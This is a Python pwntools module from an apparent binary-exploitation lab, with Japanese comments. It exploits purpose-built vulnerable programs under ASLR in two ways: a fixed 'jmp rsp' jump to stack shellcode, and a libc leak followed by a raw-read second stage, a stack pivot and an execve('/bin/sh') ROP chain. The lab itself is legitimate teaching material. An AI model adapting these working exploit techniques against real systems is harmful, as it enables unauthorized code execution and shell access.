"""ASLR を有効(/proc/sys/kernel/randomize_va_space = 2)にしたままの攻略 PoC（exploit_aslr.py の段階）。

対象:
  hello_vuln_aslr : hello.c + gadgets.S を no-pie / execstack でリンク(NX 無効)
  hello_vuln_nx   : さらに NX も有効(-z execstack なし)

hello は「情報リークの口が無い」「引数設定ガジェットがほぼ無い」「scanf(%s) が貧弱」
の三重苦。それでも gadgets.S が供給する固定ガジェットを足がかりに、次の経路を実演する:

  突破口 A (Lv2): NX 無効を突き、固定アドレスの `jmp rsp` でスタック上のシェルコードへ。
                   可変アドレスを一切含めないので ASLR を何度引いても同一ペイロードで成功。

  突破口 C (Lv3 / lv03_nx.py): NX も有効な場合の本丸。
      1) puts で libc をリーク
      2) ここで stdio の scanf に頼ると EOF が sticky で 2 段目を読めない。
         そこで「生の read(2) syscall」で fd 0 から 2 段目チェーンを受信する
         (raw fd は EOF が sticky でなく、空白バイト制約も無い)。
      3) rsp を .bss に pivot し、execve("/bin/sh") を直接 syscall で実行
         (system() だと pivot 先の狭いスタックが read-only 領域へ伸びて落ちるため、
          スタックを消費しない execve syscall を使う)。
      → ASLR + NX 両有効のまま対話シェルを取得できる。

学習・検証目的のみ。自分が管理する環境でのみ使用すること。
"""
from .common import *

from . import marker as stage_marker




# common.OFFSET / common.WS / common.PTY_BAD を共有
# 突破口 A 用。空白は ${IFS} で回避し、判定は展開後の "MARKER OK" で見る。
# 以前は echo の引数をマーカー単体にしていたため、題材が入力を echo した出力
# （printf("%s") は NUL までしか出さないので、戻り先アドレスに 0x00 が無いと
# シェルコードまで丸ごと出る）でも判定が満たされ得た。
CMD = f"id;hostname;echo${{IFS}}{stage_marker(2)}${{IFS}}OK"


# ====================================================================
# 突破口 A: 固定 jmp rsp + シェルコード（NX 無効・ASLR 無関係）
# ====================================================================
def _control_pie_blocks_fixed_gadget(jmp_rsp: int) -> bool:
    """陰性対照: PIE 有効の `hello_pie` に No PIE の固定 `jmp_rsp` を送ると SIGSEGV (-11) で落ちる（T349）。"""
    # hello_pie は長さ2バイト(LE)+本体を読む fork サーバ（PIE 有効・canary 無し、保存 RIP は buf+72）。
    body = b"A" * 72 + p64(jmp_rsp)
    io = spawn("hello_pie", no_aslr=False)
    try:
        io.send(len(body).to_bytes(2, "little") + body)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
    finally:
        io.close()
    hit = "child signal 11" in out and "child exit 0" not in out
    log.info(f"[対照] PIE 版に固定アドレス {jmp_rsp:#x} を送る -> SIGSEGV={hit}")
    return hit


def pop_shell():
    elf = ELF(binary("hello_vuln_aslr"), checksec=False)
    jmp_rsp = elf.sym["gadget_jmp_rsp"]   # -no-pie ＝ 固定アドレス
    log.info("jmp rsp (fixed) = %#x", jmp_rsp)
    if not _control_pie_blocks_fixed_gadget(jmp_rsp):
        log.failure("対照実験: PIE 版が固定アドレスで SIGSEGV しなかった")
        return False

    with context.local(arch="amd64", os="linux"):
        shellcode = asm(shellcraft.execve("/bin/sh", ["/bin/sh", "-c", CMD], 0))
    payload = flat_arch(b"A" * OFFSET, p64(jmp_rsp), shellcode)
    if any(b in WS for b in payload):
        log.failure("payload に空白バイト")
        return False

    # x64qemu.spawn() の既定は ASLR を切る（no_aslr=True）。Lv2 は ASLR 段階なので明示する。
    out, _rc = send_and_collect(
        spawn("hello_vuln_aslr", no_aslr=False), payload, timeout=5.0, decode=False
    )
    if not out:
        log.warning("出力が空（タイムアウトの可能性）")
    body = out.split(b"\n", 1)[-1].decode(errors="replace").strip()
    # 成否を返す。以前は何も返さず、呼び出し側が None を「成功」と扱っていたため、
    # シェルが取れていなくても PASS し得た（レビューで発見）。
    # 判定は展開後の形（"MARKER OK"）で見る。題材は scanf で読んだ入力をそのまま
    # printf("%s") で返すので、送った文字列がそのまま出ていても一致しない形にしてある。
    if f"{stage_marker(2)} OK" not in out.decode(errors="replace"):
        log.failure(f"期待した出力（{stage_marker(2)} OK）が出ていない")
        return False
    log.success("ASLR 有効のまま起動した /bin/sh の出力:\n%s", body)
    return True


def pop_shell_nx(retries=12):
    elf = ELF(binary("hello_vuln_nx"), checksec=False)
    # elf.libc はホストの ldd に頼るので、クロスビルドしたバイナリでは解決できない
    # （"Cannot execute ... to get /proc/self/maps"）。ゲストの libc を直接開く。
    libc = ELF(LIBC_PATH, checksec=False)
    g = lambda n: elf.sym[n]

    # 空白を含まない .bss アドレスを選ぶ（canonical PTY で送る 1 段目用）
    bss_base = elf.get_section_by_name(".bss").header.sh_addr
    bss = next(bss_base + o for o in range(0x40, 0x800, 8)
               if not any(b in PTY_BAD for b in p64(bss_base + o)))
    READ_LEN = 0x200

    # 1 段目: puts でリーク → 生 read(0, bss, LEN) で 2 段目を受信 → rsp を bss に pivot
    stage1 = flat_arch(
        b"A" * OFFSET,
        g("gadget_pop_rdi"), elf.got["puts"], elf.plt["puts"],          # leak
        g("gadget_pop_rax"), 0, g("gadget_pop_rdi"), 0,
        g("gadget_pop_rsi"), bss, g("gadget_pop_rdx"), READ_LEN,
        g("gadget_syscall"),                                            # read(0, bss, LEN)
        g("gadget_pop_rsp"), bss,                                       # pivot → 2 段目実行
    )
    if any(b in PTY_BAD for b in stage1):
        log.failure("stage1 に PTY で使えないバイトが含まれます")
        return False

    for attempt in range(retries):
        master_fd, slave_fd = pty.openpty()
        set_tty_canonical(slave_fd)
        # バイナリは x64/ にあるので common.binary() で解決する（以前は "./hello_vuln_nx"
        # を直接叩いていて、この経路が一度も走っていなかったため気づかなかった）
        p = subprocess.Popen(argv("hello_vuln_nx"), stdin=slave_fd, stdout=slave_fd, stderr=slave_fd,
                             close_fds=True, start_new_session=True)
        # 親は slave を持たない（持ち続けると子の死が master に EOF/EIO で届かない。T77）。
        os.close(slave_fd)

        try:
            os.write(master_fd, stage1 + b"\n")
            time.sleep(0.08)
            os.write(master_fd, b"\x04")                 # EOF → 1 段目発火(leak + read 待ち)
            data = read_for(master_fd, 0.4)
            idx = data.find(b"\n")
            if idx < 0 or len(data) < idx + 7:
                continue
            base = u64(data[idx + 1:idx + 7].ljust(8, b"\x00")) - libc.sym["puts"]
            if base & 0xFFF or base < 0x1000000000:
                continue

            binsh = base + next(libc.search(b"/bin/sh\x00"))
            # 2 段目: execve("/bin/sh", NULL, NULL) を直接 syscall（スタックを消費しない）
            stage2 = flat_arch(
                g("gadget_pop_rax"), 59, g("gadget_pop_rdi"), binsh,
                g("gadget_pop_rsi"), 0, g("gadget_pop_rdx"), 0, g("gadget_syscall"),
            )
            tty.setraw(master_fd)                        # 2 段目は raw で生バイトを read させる
            os.write(master_fd, stage2)
            time.sleep(0.15)
            # 空白を ${IFS} にして 1 トークンで送る。シェルが動けば "MARKER OK" に展開されるが、
            # 動かずに題材が入力を echo した場合は "${IFS}" が残るので、echo では判定文字列にならない。
            os.write(master_fd, f"id;hostname;echo${{IFS}}{stage_marker(3)}${{IFS}}OK\n".encode())
            time.sleep(0.1)
            out = read_for(master_fd, t=0.8, stop_on=b" OK\n")
        finally:
            reap(p)
            os.close(master_fd)

        if f"{stage_marker(3)} OK".encode() in out or b"uid=" in out:
            log.success("libc base = %#x", base)
            log.success("NX+ASLR 両有効のまま取得した /bin/sh の出力（try %d）:\n%s",
                        attempt, out.decode(errors="replace").strip())
            return True
    log.failure("%d 回試行しましたが失敗しました", retries)
    return False


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    # このモジュールは Lv2（ASLR 単独）の段階。Lv3（NX も有効）は lv03_nx.py が
    # pop_shell_nx() を呼ぶ。以前は run() が main() を parse_args([]) で呼んでいたため
    # --nx が常に False になり、Lv3 が Lv2 の経路を走っていた（NX を実演していない
    # 偽陽性。Lv3 の判定を台帳の marker に締めたときに発覚した）。
    return bool(pop_shell())
